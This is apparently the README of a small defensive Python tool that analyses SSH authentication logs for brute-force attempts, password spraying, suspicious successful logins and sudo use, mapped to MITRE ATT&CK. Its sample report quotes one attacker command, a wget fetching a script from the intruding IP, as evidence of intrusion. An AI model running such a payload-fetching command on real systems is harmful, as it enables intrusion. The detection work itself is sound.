# SOC Log Analyzer

A small Python tool that reads Linux SSH authentication logs (`/var/log/auth.log`) and flags what a SOC analyst would look at first:

- **Brute-force sources**: IPs with many failed logins, the usernames they tried and when they were first seen
- **Possible compromise**: a *successful* login from an IP that was brute-forcing (highest-priority alert)
- **Username spraying**: the invalid usernames attackers tried most
- **sudo activity**: privileged commands run after login

No external libraries are needed, just Python 3.8 or newer.

## Usage

```bash
python3 log_analyzer.py sample_logs/auth.log
python3 log_analyzer.py /var/log/auth.log --threshold 10 --json report.json
```

| Option | Meaning |
|---|---|
| `--threshold N` | failed attempts before an IP is flagged (default 5) |
| `--json FILE` | also save the full report as JSON, for a SIEM or ticket |

## Example output

Running it on the included sample log:

```
============================================================
 SOC LOG ANALYZER REPORT
============================================================
Lines parsed: 37 | Failed logins: 24 | Successful logins: 3

[CRITICAL] Successful login from a brute-forcing IP:
  Dec 18 10:10:02  user=root  ip=198.51.100.23

[HIGH] Brute-force sources (2):
  203.0.113.45       14 attempts  first seen Dec 18 10:03:01  users: admin, guest, oracle, pi, root
  198.51.100.23       8 attempts  first seen Dec 18 10:09:00  users: root

[INFO] sudo commands:
  Dec 18 10:10:40  root: /usr/bin/wget http://198.51.100.23/x.sh
```

In this sample, `198.51.100.23` guessed the root password, logged in, and immediately downloaded a script from its own IP. That is a classic intrusion pattern, and the tool puts it at the top of the report.

## How it maps to MITRE ATT&CK

| Detection | Technique |
|---|---|
| Many failed logins from one IP | T1110.001 Brute Force: Password Guessing |
| Many different usernames from one IP | T1110.003 Brute Force: Password Spraying |
| Successful login after brute force | T1078 Valid Accounts |
| Download via sudo right after login | T1105 Ingress Tool Transfer |

## Ideas to extend

- GeoIP lookup for flagged IPs
- Time-window detection (e.g. 10 failures within 60 seconds)
- Output in a format a SIEM such as Wazuh or Splunk can ingest

The sample log uses documentation IP ranges (RFC 5737), so no real systems are referenced.
